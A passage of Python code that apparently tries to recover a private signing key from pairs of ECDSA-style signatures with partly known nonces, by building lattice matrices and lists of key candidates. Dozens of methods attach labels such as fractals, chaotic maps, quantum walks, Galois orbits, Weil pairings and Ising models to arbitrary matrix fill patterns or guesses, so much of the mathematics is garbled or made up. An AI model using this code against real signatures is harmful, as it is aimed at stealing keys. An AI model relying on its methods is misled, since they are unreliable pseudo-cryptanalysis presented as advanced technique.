            site_mean = float((d_approx + offset) % N_val)
            site_precision = 1.0 / (N_val // 50)**2
            sites.append((site_mean, site_precision))
        cavity = []
        for _ in range(n_iterations):
            cavity = []
            for i in range(len(sites)):
                total_mean = 0.0
                total_prec = 0.0
                for j in range(len(sites)):
                    if i != j:
                        total_mean += sites[j][0] * sites[j][1]
                        total_prec += sites[j][1]
                if total_prec > 0:
                    cavity_mean = total_mean / total_prec
                    cavity_prec = total_prec
                else:
                    cavity_mean = float(d_approx)
                    cavity_prec = 1e-10
                cavity.append((cavity_mean, cavity_prec))
            for i in range(len(sites)):
                sites[i] = ((sites[i][0] + cavity[i][0]) / 2, sites[i][1] + cavity[i][1])
        if sites:
            final_mean = sum(s[0] * s[1] for s in sites) / sum(s[1] for s in sites)
            return int(final_mean) % N_val
        return d_approx

class FractalLatticeConstructors:
    @staticmethod
    def build_sierpinski_lattice(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, dim, bound):
        M = IntegerMatrix(dim, dim)
        scale = int(bound * 4)
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        M[0, 0] = int(N_val * scale)
        def sierpinski_pattern(row, col, size):
            if size == 1:
                return True
            half = size // 2
            if row < half and col < half:
                return False
            return sierpinski_pattern(row % half, col % half, half)
        size = 1
        while size < dim:
            size *= 2
        for i in range(1, dim):
            M[i, 0] = int(delta_r * scale)
            M[i, i] = int(bound)
            for j in range(1, dim):
                if i != j and sierpinski_pattern(i, j, size):
                    M[i, j] = int(delta_z * scale)
        return M

    @staticmethod
    def build_cantor_lattice(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, dim, bound):
        M = IntegerMatrix(dim, dim)
        scale = int(bound * 4)
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        M[0, 0] = int(N_val * scale)
        def cantor_set_index(idx):
            while idx > 0:
                if idx % 3 == 1:
                    return True
                idx //= 3
            return False
        for i in range(1, dim):
            M[i, 0] = int(delta_r * scale)
            M[i, i] = int(bound)
            for j in range(1, dim):
                if i != j and cantor_set_index(abs(i - j)):
                    M[i, j] = int(delta_z * scale)
        return M

    @staticmethod
    def build_mandelbrot_lattice(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, dim, bound):
        M = IntegerMatrix(dim, dim)
        scale = int(bound * 4)
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        M[0, 0] = int(N_val * scale)
        for i in range(1, dim):
            M[i, 0] = int(delta_r * scale)
            M[i, i] = int(bound)
            for j in range(1, dim):
                if i != j:
                    c_real = (i - dim // 2) / (dim / 4.0)
                    c_imag = (j - dim // 2) / (dim / 4.0)
                    z_real, z_imag = 0.0, 0.0
                    escaped = 0
                    for _ in range(20):
                        z_real_new = z_real * z_real - z_imag * z_imag + c_real
                        z_imag_new = 2 * z_real * z_imag + c_imag
                        z_real, z_imag = z_real_new, z_imag_new
                        if z_real * z_real + z_imag * z_imag > 4:
                            escaped = 1
                            break
                    if not escaped:
                        M[i, j] = int(delta_z * scale)
        return M

    @staticmethod
    def build_koch_lattice(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, dim, bound):
        M = IntegerMatrix(dim, dim)
        scale = int(bound * 4)
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        M[0, 0] = int(N_val * scale)
        def koch_level(distance):
            level = 0
            while distance > 0 and level < 6:
                if distance % 4 == 1 or distance % 4 == 3:
                    return level
                distance //= 4
                level += 1
            return level
        for i in range(1, dim):
            M[i, 0] = int(delta_r * scale)
            M[i, i] = int(bound)
            for j in range(1, dim):
                if i != j:
                    level = koch_level(abs(i - j))
                    M[i, j] = int(delta_z * scale * (level + 1))
        return M

    @staticmethod
    def build_dragon_curve_lattice(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, dim, bound):
        M = IntegerMatrix(dim, dim)
        scale = int(bound * 4)
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        M[0, 0] = int(N_val * scale)
        def dragon_turn(n):
            turn = 0
            while n > 0:
                if n % 2 == 1:
                    return turn
                n //= 2
                turn = 1 - turn
            return 0
        for i in range(1, dim):
            M[i, 0] = int(delta_r * scale)
            M[i, i] = int(bound)
            for j in range(1, dim):
                if i != j and dragon_turn(abs(i - j)):
                    M[i, j] = int(delta_z * scale)
        return M

class IteratedFunctionSystemLattice:
    @staticmethod
    def build_ifs_lattice(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, dim, bound):
        M = IntegerMatrix(dim, dim)
        scale = int(bound * 4)
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        M[0, 0] = int(N_val * scale)
        transforms = [
            lambda x: (x * 50) % dim,
            lambda x: (x * 50 + dim // 3) % dim,
            lambda x: (x * 50 + 2 * dim // 3) % dim,
        ]
        for i in range(1, dim):
            M[i, 0] = int(delta_r * scale)
            M[i, i] = int(bound)
            for t in transforms:
                j = t(i)
                if j > 0 and j < dim and j != i:
                    M[i, j] = int(delta_z * scale)
        return M

    @staticmethod
    def build_barnsley_fern_lattice(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, dim, bound):
        M = IntegerMatrix(dim, dim)
        scale = int(bound * 4)
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        M[0, 0] = int(N_val * scale)
        def fern_transform(idx):
            r = idx % 100
            if r < 1:
                return (idx * 0) % dim
            elif r < 86:
                return (idx * 85) % dim
            elif r < 93:
                return (idx * 30 + dim // 3) % dim
            else:
                return (idx * 30 - dim // 3) % dim
        for i in range(1, dim):
            M[i, 0] = int(delta_r * scale)
            M[i, i] = int(bound)
            j = fern_transform(i)
            if j > 0 and j < dim and j != i:
                M[i, j] = int(delta_z * scale)
        return M

class ChaosTheoryLatticeConstructors:
    @staticmethod
    def build_logistic_map_lattice(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, dim, bound, chaos_param=3.99):
        M = IntegerMatrix(dim, dim)
        scale = int(bound * 4)
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        M[0, 0] = int(N_val * scale)
        x = 0.5
        sequence = []
        for _ in range(dim * 2):
            x = chaos_param * x * (1 - x)
            sequence.append(int(x * dim))
        for i in range(1, dim):
            M[i, 0] = int(delta_r * scale)
            M[i, i] = int(bound)
            idx = i % len(sequence)
            j = sequence[idx]
            if j > 0 and j < dim and j != i:
                M[i, j] = int(delta_z * scale)
            if idx + 1 < len(sequence):
                j2 = sequence[idx + 1]
                if j2 > 0 and j2 < dim and j2 != i and j2 != j:
                    M[i, j2] = int(delta_r * scale)
        return M

    @staticmethod
    def build_henon_map_lattice(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, dim, bound):
        M = IntegerMatrix(dim, dim)
        scale = int(bound * 4)
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        M[0, 0] = int(N_val * scale)
        x, y = 0.1, 0.1
        a, b = 1.4, 0.3
        points = []
        for _ in range(dim * 2):
            x_new = 1 - a * x * x + y
            y_new = b * x
            x, y = x_new, y_new
            points.append((int(abs(x) * dim) % dim, int(abs(y) * dim) % dim))
        for i in range(1, dim):
            M[i, 0] = int(delta_r * scale)
            M[i, i] = int(bound)
            if i < len(points):
                j, _ = points[i]
                if j > 0 and j < dim and j != i:
                    M[i, j] = int(delta_z * scale)
        return M

    @staticmethod
    def build_lorenz_lattice(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, dim, bound):
        M = IntegerMatrix(dim, dim)
        scale = int(bound * 4)
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        M[0, 0] = int(N_val * scale)
        x, y, z = 1.0, 1.0, 1.0
        sigma, rho, beta = 10.0, 28.0, 8.0 / 3.0
        dt = 0.01
        points = []
        for _ in range(dim * 2):
            dx = sigma * (y - x)
            dy = x * (rho - z) - y
            dz = x * y - beta * z
            x += dx * dt
            y += dy * dt
            z += dz * dt
            points.append((int(abs(x) * 100) % dim, int(abs(y) * 100) % dim, int(abs(z) * 100) % dim))
        for i in range(1, dim):
            M[i, 0] = int(delta_r * scale)
            M[i, i] = int(bound)
            if i < len(points):
                j, k, _ = points[i]
                if j > 0 and j < dim and j != i:
                    M[i, j] = int(delta_z * scale)
                if k > 0 and k < dim and k != i and k != j:
                    M[i, k] = int(delta_r * scale)
        return M

    @staticmethod
    def build_rossler_lattice(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, dim, bound):
        M = IntegerMatrix(dim, dim)
        scale = int(bound * 4)
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        M[0, 0] = int(N_val * scale)
        x, y, z = 1.0, 1.0, 1.0
        a, b, c = 0.2, 0.2, 5.7
        dt = 0.01
        for i in range(1, dim):
            dx = -y - z
            dy = x + a * y
            dz = b + z * (x - c)
            x += dx * dt
            y += dy * dt
            z += dz * dt
            M[i, 0] = int(delta_r * scale)
            M[i, i] = int(bound)
            j = int(abs(x) * 100) % dim
            if j > 0 and j < dim and j != i:
                M[i, j] = int(delta_z * scale)
        return M

class AdvancedKummerApproach:
    @staticmethod
    def kummer_extension_search(s1, s2, z1, z2, r1, r2, N_val, mask, known_val):
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        if delta_r == 0:
            return None
        d_approx = (delta_z * pow(delta_r, -1, N_val)) % N_val
        candidates = [d_approx]
        for n in range(2, 50):
            try:
                nth_root = pow(d_approx, (N_val - 1) // n + 1, N_val) if N_val % n == 1 else None
                if nth_root and nth_root > 0 and nth_root < N_val:
                    candidates.append(nth_root)
            except Exception:
                continue
        for a in range(1, 20):
            for b in range(1, 20):
                try:
                    power = pow(a, b, N_val)
                    if power > 0 and power < N_val:
                        candidates.append((d_approx + power) % N_val)
                        candidates.append((d_approx * power) % N_val)
                except Exception:
                    continue
        return list(set(c for c in candidates if 0 < c < N_val))

    @staticmethod
    def cyclotomic_field_search(s1, s2, z1, z2, r1, r2, N_val, mask, known_val):
        import math
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        if delta_r == 0:
            return None
        d_approx = (delta_z * pow(delta_r, -1, N_val)) % N_val
        candidates = [d_approx]
        for n in range(3, 30):
            try:
                zeta_approx = int(N_val / n)
                real_part = 0
                for k in range(1, n):
                    angle = 2 * math.pi * k / n
                    real_part += int(Decimal(math.cos(angle)) * Decimal(d_approx))

                result = (real_part // max(n - 1, 1)) % N_val
                if result > 0 and result < N_val:
                    candidates.append(result)
            except Exception:
                continue
        return list(set(c for c in candidates if 0 < c < N_val))

    @staticmethod
    def hilbert_class_field_approach(s1, s2, z1, z2, r1, r2, N_val, mask, known_val):
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        if delta_r == 0:
            return None
        d_approx = (delta_z * pow(delta_r, -1, N_val)) % N_val
        discriminants = [d_approx**2 - 4*N_val, d_approx**2 + 4*N_val]
        candidates = [d_approx]
        for D in discriminants:
            D_mod = D % N_val
            if D_mod >= 0:
                try:
                    sqrt_approx = int(D_mod ** 0.5)
                    for offset in [-2, -1, 0, 1, 2]:
                        test = (sqrt_approx + offset) ** 2 % N_val
                        if test == D_mod % N_val:
                            j_invariant = (d_approx + sqrt_approx + offset) % N_val
                            if j_invariant > 0 and j_invariant < N_val:
                                candidates.append(j_invariant)
                except Exception:
                    continue
        return list(set(c for c in candidates if 0 < c < N_val))

class AdvancedGaloisTheory:
    @staticmethod
    def galois_orbit_search(s1, s2, z1, z2, r1, r2, N_val, mask, known_val):
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        if delta_r == 0:
            return None
        d_approx = (delta_z * pow(delta_r, -1, N_val)) % N_val
        orbit = set([d_approx])
        generators = [delta_r % N_val, delta_z % N_val, (delta_r + delta_z) % N_val]
        for _ in range(10):
            new_elements = set()
            for elem in list(orbit)[:50]:
                for g in generators:
                    new_elements.add((elem + g) % N_val)
                    new_elements.add((elem - g) % N_val)
                    try:
                        new_elements.add((elem * pow(g, -1, N_val)) % N_val)
                    except Exception:
                        continue
            orbit.update(new_elements)
            if len(orbit) > 200:
                break
        return list(orbit)

    @staticmethod
    def fixed_field_approach(s1, s2, z1, z2, r1, r2, N_val, mask, known_val):
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        if delta_r == 0:
            return None
        d_approx = (delta_z * pow(delta_r, -1, N_val)) % N_val
        fixed = []
        for g in [delta_r, delta_z, (delta_r + delta_z) % N_val]:
            if g == 0:
                continue
            try:
                inv_g = pow(g, -1, N_val)
                conj = (inv_g * d_approx * g) % N_val
                if conj == d_approx:
                    fixed.append(g)
                for k in range(1, 10):
                    elem = (d_approx + k * g) % N_val
                    fixed.append(elem)
            except Exception:
                continue
        return list(set(c for c in fixed if 0 < c < N_val))

class ArithmeticGeometryEngine:
    @staticmethod
    def elliptic_curve_analogy(s1, s2, z1, z2, r1, r2, N_val, mask, known_val):
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        if delta_r == 0:
            return None
        d_approx = (delta_z * pow(delta_r, -1, N_val)) % N_val
        a = (delta_r) % N_val
        b = (delta_z) % N_val
        candidates = [d_approx]
        for x in range(1, 100):
            try:
                rhs = (x**3 + a * x + b) % N_val
                y_approx = int(pow(rhs, (N_val + 1) // 4, N_val)) if N_val % 4 == 3 else int(rhs ** 0.5)
                point_sum = (x + y_approx) % N_val
                if point_sum > 0 and point_sum < N_val:
                    candidates.append(point_sum)
                    candidates.append((d_approx + point_sum) % N_val)
            except Exception:
                continue
        return list(set(c for c in candidates if 0 < c < N_val))

    @staticmethod
    def tate_module_approach(s1, s2, z1, z2, r1, r2, N_val, mask, known_val):
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        if delta_r == 0:
            return None
        d_approx = (delta_z * pow(delta_r, -1, N_val)) % N_val
        candidates = [d_approx]
        for p in [2, 3, 5, 7, 11, 13]:
            try:
                p_part = d_approx % (p ** 5)
                tate_elem = sum((p_part // (p ** i)) % p * (N_val // p) for i in range(5)) % N_val
                if tate_elem > 0 and tate_elem < N_val:
                    candidates.append(tate_elem)
            except Exception:
                continue
        return list(set(c for c in candidates if 0 < c < N_val))

    @staticmethod
    def weil_pairing_analogy(s1, s2, z1, z2, r1, r2, N_val, mask, known_val):
        import math
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        if delta_r == 0:
            return None
        d_approx = (delta_z * pow(delta_r, -1, N_val)) % N_val
        candidates = [d_approx]
        for m in range(2, 20):
            try:
                zeta_m = complex(math.cos(2 * math.pi / m), math.sin(2 * math.pi / m))
                weil_approx = int(abs(zeta_m.real) * d_approx) % N_val
                if weil_approx > 0 and weil_approx < N_val:
                    candidates.append(weil_approx)
            except Exception:
                continue
        return list(set(c for c in candidates if 0 < c < N_val))

    @staticmethod
    def hasse_principle_search(s1, s2, z1, z2, r1, r2, N_val, mask, known_val):
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        if delta_r == 0:
            return None
        d_approx = (delta_z * pow(delta_r, -1, N_val)) % N_val
        local_solutions = []
        for p in [2, 3, 5, 7, 11, 13, 17, 19, 23, 29, 31]:
            if p >= N_val:
                continue
            d_mod = d_approx % p
            if d_mod > 0:
                local_solutions.append((d_mod, p))
        if not local_solutions:
            return None
        candidates = []
        for d_mod, p in local_solutions:
            lift = d_mod
            for power in range(1, 5):
                lift += (d_approx % (p ** power)) // p * (p ** power)
            candidates.append(lift % N_val)
        candidates.append(d_approx)
        return list(set(c for c in candidates if 0 < c < N_val))

    @staticmethod
    def poincare_series_search(s1, s2, z1, z2, r1, r2, N_val, mask, known_val):
        import math
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        if delta_r == 0:
            return None
        d_approx = (delta_z * pow(delta_r, -1, N_val)) % N_val
        series_sum = 0
        for n in range(1, 50):
            term = (pow(delta_r, n, N_val) * pow(n, -1, N_val)) % N_val if math.gcd(n, N_val) == 1 else 0
            series_sum = (series_sum + term) % N_val
        candidates = [(d_approx + series_sum) % N_val, series_sum]
        return list(set(c for c in candidates if 0 < c < N_val))

    @staticmethod
    def zeta_function_approach(s1, s2, z1, z2, r1, r2, N_val, mask, known_val):
        import math
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        if delta_r == 0:
            return None
        d_approx = (delta_z * pow(delta_r, -1, N_val)) % N_val
        zeta_approx = 0
        for n in range(1, 100):
            zeta_approx = (zeta_approx + pow(n, -1, N_val) if math.gcd(n, N_val) == 1 else 0) % N_val
        candidates = [(d_approx + zeta_approx) % N_val, zeta_approx]
        return list(set(c for c in candidates if 0 < c < N_val))

class QuantumInspiredLatticeEngine:
    @staticmethod
    def build_quantum_walk_lattice(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, dim, bound):
        import math
        M = IntegerMatrix(dim, dim)
        scale = int(bound * 4)
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        M[0, 0] = int(N_val * scale)
        coin_op = [[1/math.sqrt(2), 1/math.sqrt(2)], [1/math.sqrt(2), -1/math.sqrt(2)]]
        position = dim // 2
        coin_state = 0
        for i in range(1, dim):
            M[i, 0] = int(delta_r * scale)
            M[i, i] = int(bound)
            if coin_state == 0:
                position = (position + 1) % dim
            else:
                position = (position - 1) % dim
            if position > 0 and position < dim and position != i:
                M[i, position] = int(delta_z * scale)
            coin_state = 0 if coin_op[coin_state][0] > coin_op[coin_state][1] else 1
        return M

    @staticmethod
    def build_quantum_fourier_lattice(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, dim, bound):
        import math
        M = IntegerMatrix(dim, dim)
        scale = int(bound * 4)
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        M[0, 0] = int(N_val * scale)
        for i in range(1, dim):
            M[i, 0] = int(delta_r * scale)
            M[i, i] = int(bound)
            for j in range(1, dim):
                if i != j:
                    phase = int(1000 * math.cos(2 * math.pi * i * j / dim))
                    M[i, j] = int(delta_z * scale * phase / 1000)
        return M

    @staticmethod
    def build_quantum_entanglement_lattice(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, dim, bound):
        M = IntegerMatrix(dim, dim)
        scale = int(bound * 4)
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        M[0, 0] = int(N_val * scale)
        pairings = [(i, dim - i) for i in range(1, dim // 2)]
        for i in range(1, dim):
            M[i, 0] = int(delta_r * scale)
            M[i, i] = int(bound)
        for a, b in pairings:
            if a < dim and b < dim and a > 0 and b > 0:
                M[a, b] = int(delta_z * scale)
                M[b, a] = int(delta_z * scale)
        return M

    @staticmethod
    def build_quantum_annealing_lattice(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, dim, bound):
        import random
        M = IntegerMatrix(dim, dim)
        scale = int(bound * 4)
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        M[0, 0] = int(N_val * scale)
        random.seed(42)
        for i in range(1, dim):
            M[i, 0] = int(delta_r * scale)
            M[i, i] = int(bound)
            for j in range(i + 1, min(dim, i + 5)):
                coupling = random.choice([-1, 1]) * int(delta_z * scale)
                M[i, j] = coupling
                M[j, i] = coupling
        return M

class InformationGeometryEngine:
    @staticmethod
    def fisher_information_lattice(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, dim, bound):
        M = IntegerMatrix(dim, dim)
        scale = int(bound * 4)
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        M[0, 0] = int(N_val * scale)
        for i in range(1, dim):
            M[i, 0] = int(delta_r * scale)
            M[i, i] = int(bound)
            for j in range(1, dim):
                if i != j:
                    fisher = int(1000.0 / (1.0 + (i - j) ** 2))
                    M[i, j] = int(delta_z * scale * fisher / 1000)
        return M

    @staticmethod
    def natural_gradient_lattice(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, dim, bound):
        M = IntegerMatrix(dim, dim)
        scale = int(bound * 4)
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        M[0, 0] = int(N_val * scale)
        for i in range(1, dim):
            M[i, 0] = int(delta_r * scale)
            M[i, i] = int(bound)
            for j in range(1, dim):
                if i != j:
                    metric = int(1000.0 * math.exp(-abs(i - j) / 10.0))
                    M[i, j] = int(delta_z * scale * metric / 1000)
        return M

class DynamicalSystemsLattice:
    @staticmethod
    def build_arnold_cat_map_lattice(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, dim, bound):
        M = IntegerMatrix(dim, dim)
        scale = int(bound * 4)
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        M[0, 0] = int(N_val * scale)
        a, b, c, d = 2, 1, 1, 1
        for i in range(1, dim):
            M[i, 0] = int(delta_r * scale)
            M[i, i] = int(bound)
            j = (a * i + b) % dim
            k = (c * i + d) % dim
            if j > 0 and j < dim and j != i:
                M[i, j] = int(delta_z * scale)
            if k > 0 and k < dim and k != i and k != j:
                M[i, k] = int(delta_r * scale)
        return M

    @staticmethod
    def build_tent_map_lattice(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, dim, bound):
        M = IntegerMatrix(dim, dim)
        scale = int(bound * 4)
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        M[0, 0] = int(N_val * scale)
        mu = 2
        x = 0.3
        sequence = []
        for _ in range(dim):
            if x < 0.5:
                x = mu * x
            else:
                x = mu * (1 - x)
            sequence.append(int(x * dim) % dim)
        for i in range(1, dim):
            M[i, 0] = int(delta_r * scale)
            M[i, i] = int(bound)
            if i < len(sequence):
                j = sequence[i]
                if j > 0 and j < dim and j != i:
                    M[i, j] = int(delta_z * scale)
        return M

    @staticmethod
    def build_circle_map_lattice(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, dim, bound):
        import math
        M = IntegerMatrix(dim, dim)
        scale = int(bound * 4)
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        M[0, 0] = int(N_val * scale)
        theta = 0.0
        Omega = 0.5
        K = 1.0
        for i in range(1, dim):
            theta = (theta + Omega - K / (2 * math.pi) * math.sin(2 * math.pi * theta)) % 1.0
            M[i, 0] = int(delta_r * scale)
            M[i, i] = int(bound)
            j = int(theta * dim) % dim
            if j > 0 and j < dim and j != i:
                M[i, j] = int(delta_z * scale)
        return M

    @staticmethod
    def build_chebyshev_map_lattice(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, dim, bound):
        import math
        M = IntegerMatrix(dim, dim)
        scale = int(bound * 4)
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        M[0, 0] = int(N_val * scale)
        x = 0.4
        for i in range(1, dim):
            x = math.cos(2 * math.acos(x))
            M[i, 0] = int(delta_r * scale)
            M[i, i] = int(bound)
            j = int(abs(x) * dim) % dim
            if j > 0 and j < dim and j != i:
                M[i, j] = int(delta_z * scale)
        return M

class StatisticalMechanicsLattice:
    @staticmethod
    def build_ising_lattice(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, dim, bound):
        M = IntegerMatrix(dim, dim)
        scale = int(bound * 4)
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        M[0, 0] = int(N_val * scale)
        J = 1
        for i in range(1, dim):
            M[i, 0] = int(delta_r * scale)
            M[i, i] = int(bound)
            for j in range(1, dim):
                if i != j:
                    distance = min(abs(i - j), dim - abs(i - j))
                    coupling = J if distance == 1 else 0
                    if coupling:
                        M[i, j] = int(delta_z * scale) if (i + j) % 2 == 0 else int(-delta_z * scale)
        return M

    @staticmethod
    def build_potts_model_lattice(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, dim, bound, q=3):
        M = IntegerMatrix(dim, dim)
        scale = int(bound * 4)
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        M[0, 0] = int(N_val * scale)
        for i in range(1, dim):
            M[i, 0] = int(delta_r * scale)
            M[i, i] = int(bound)
            for j in range(1, dim):
                if i != j and abs(i - j) == 1:
                    spin_i = i % q
                    spin_j = j % q
                    if spin_i == spin_j:
                        M[i, j] = int(delta_z * scale)
        return M

    @staticmethod
    def build_xy_model_lattice(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, dim, bound):
        import math
        M = IntegerMatrix(dim, dim)
        scale = int(bound * 4)
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        M[0, 0] = int(N_val * scale)
        for i in range(1, dim):
            M[i, 0] = int(delta_r * scale)
            M[i, i] = int(bound)
            for j in range(1, dim):
                if i != j and abs(i - j) == 1:
                    theta_i = 2 * math.pi * i / dim
                    theta_j = 2 * math.pi * j / dim
                    coupling = int(1000 * math.cos(theta_i - theta_j))
                    M[i, j] = int(delta_z * scale * coupling / 1000)
        return M

    @staticmethod
    def build_percolation_lattice(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, dim, bound, p=0.6):
        import random
        M = IntegerMatrix(dim, dim)
        scale = int(bound * 4)
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        M[0, 0] = int(N_val * scale)
        random.seed(42)
        for i in range(1, dim):
            M[i, 0] = int(delta_r * scale)
            M[i, i] = int(bound)
            for j in range(1, dim):
                if i != j and abs(i - j) == 1 and random.random() < p:
                    M[i, j] = int(delta_z * scale)
        return M

class NumberFieldLatticeEngine:
    @staticmethod
    def build_quadratic_field_lattice(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, dim, bound):
        M = IntegerMatrix(dim, dim)
        scale = int(bound * 4)
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        M[0, 0] = int(N_val * scale)
        D = (delta_r ** 2 - 4 * delta_z) % N_val
        for i in range(1, dim):
            a = i
            b = (i * D) % dim if D != 0 else 1
            M[i, 0] = int(delta_r * scale)
            M[i, i] = int(bound)
            if b > 0 and b < dim and b != i:
                M[i, b] = int(delta_z * scale)
            conjugate = (a - b) % dim
            if conjugate > 0 and conjugate < dim and conjugate != i and conjugate != b:
                M[i, conjugate] = int(delta_r * scale)
        return M

    @staticmethod
    def build_cyclotomic_field_lattice(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, dim, bound):
        M = IntegerMatrix(dim, dim)
        scale = int(bound * 4)
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        M[0, 0] = int(N_val * scale)
        n = min(dim - 1, 20)
        for i in range(1, dim):
            M[i, 0] = int(delta_r * scale)
            M[i, i] = int(bound)
            for j in range(1, dim):
                if i != j and j <= n:
                    root = int(1000 * math.cos(2 * math.pi * j / n))
                    M[i, j] = int(delta_z * scale * root / 1000)
        return M

    @staticmethod
    def build_real_embedding_lattice(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, dim, bound):
        M = IntegerMatrix(dim, dim)
        scale = int(bound * 4)
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        M[0, 0] = int(N_val * scale)
        for i in range(1, dim):
            embedding = int(1000 * math.sin(2 * math.pi * i / dim))
            M[i, 0] = int(delta_r * scale)
            M[i, i] = int(bound)
            j = (i + embedding) % dim
            if j > 0 and j < dim and j != i:
                M[i, j] = int(delta_z * scale)
        return M

    @staticmethod
    def build_complex_multiplication_lattice(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, dim, bound):
        M = IntegerMatrix(dim, dim)
        scale = int(bound * 4)
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        M[0, 0] = int(N_val * scale)
        tau = complex(0.5, math.sqrt(3) / 2)
        for i in range(1, dim):
            re = int(1000 * (i * tau.real % 1.0))
            im = int(1000 * (i * tau.imag % 1.0))
            M[i, 0] = int(delta_r * scale)
            M[i, i] = int(bound)
            j = (i + re + im) % dim
            if j > 0 and j < dim and j != i:
                M[i, j] = int(delta_z * scale)
        return M

class AdvancedMultiSignatureLatticeEngine:
    @staticmethod
    def build_weighted_multi_signature_lattice(signatures, mask, known_val, N_val, weights=None):
        n = len(signatures)
        dim = min(n * 2 + 1, 246)
        bound = 2 ** (256 - bin(mask).count('1'))
        scale = int(bound * 4)
        M = IntegerMatrix(dim, dim)
        M[0, 0] = int(N_val * scale)
        if weights is None:
            weights = [1.0] * n
        for i in range(1, min(n + 1, dim)):
            s1 = signatures[(i - 1) % n]
            s2 = signatures[i % n]
            delta_z = (s1.z - s2.z) % N_val
            delta_r = (s1.r - s2.r) % N_val
            w = int(weights[(i - 1) % len(weights)] * 1000)
            M[i, 0] = int(delta_r * scale * w / 1000)
            M[i, i] = int(bound)
            if i + 1 < dim:
                M[i, i + 1] = int(delta_z * scale * w / 1000)
        return M

    @staticmethod
    def build_layered_multi_signature_lattice(signatures, mask, known_val, N_val, layers=3):
        n = len(signatures)
        dim = min(n * layers + 1, 246)
        bound = 2 ** (256 - bin(mask).count('1'))
        scale = int(bound * 4)
        M = IntegerMatrix(dim, dim)
        M[0, 0] = int(N_val * scale)
        for layer in range(layers):
            offset = layer * n + 1
            for i in range(n):
                row = offset + i
                if row >= dim:
                    break
                s1 = signatures[i]
                s2 = signatures[(i + layer + 1) % n]
                delta_z = (s1.z - s2.z) % N_val
                delta_r = (s1.r - s2.r) % N_val
                M[row, 0] = int(delta_r * scale)
                M[row, row] = int(bound)
                next_row = offset + (i + 1) % n
                if next_row < dim:
                    M[row, next_row] = int(delta_z * scale)
        return M

    @staticmethod
    def build_attention_multi_signature_lattice(signatures, mask, known_val, N_val):
        n = len(signatures)
        dim = min(n + 1, 246)
        bound = 2 ** (256 - bin(mask).count('1'))
        scale = int(bound * 4)
        M = IntegerMatrix(dim, dim)
        M[0, 0] = int(N_val * scale)
        query_signature = signatures[0]
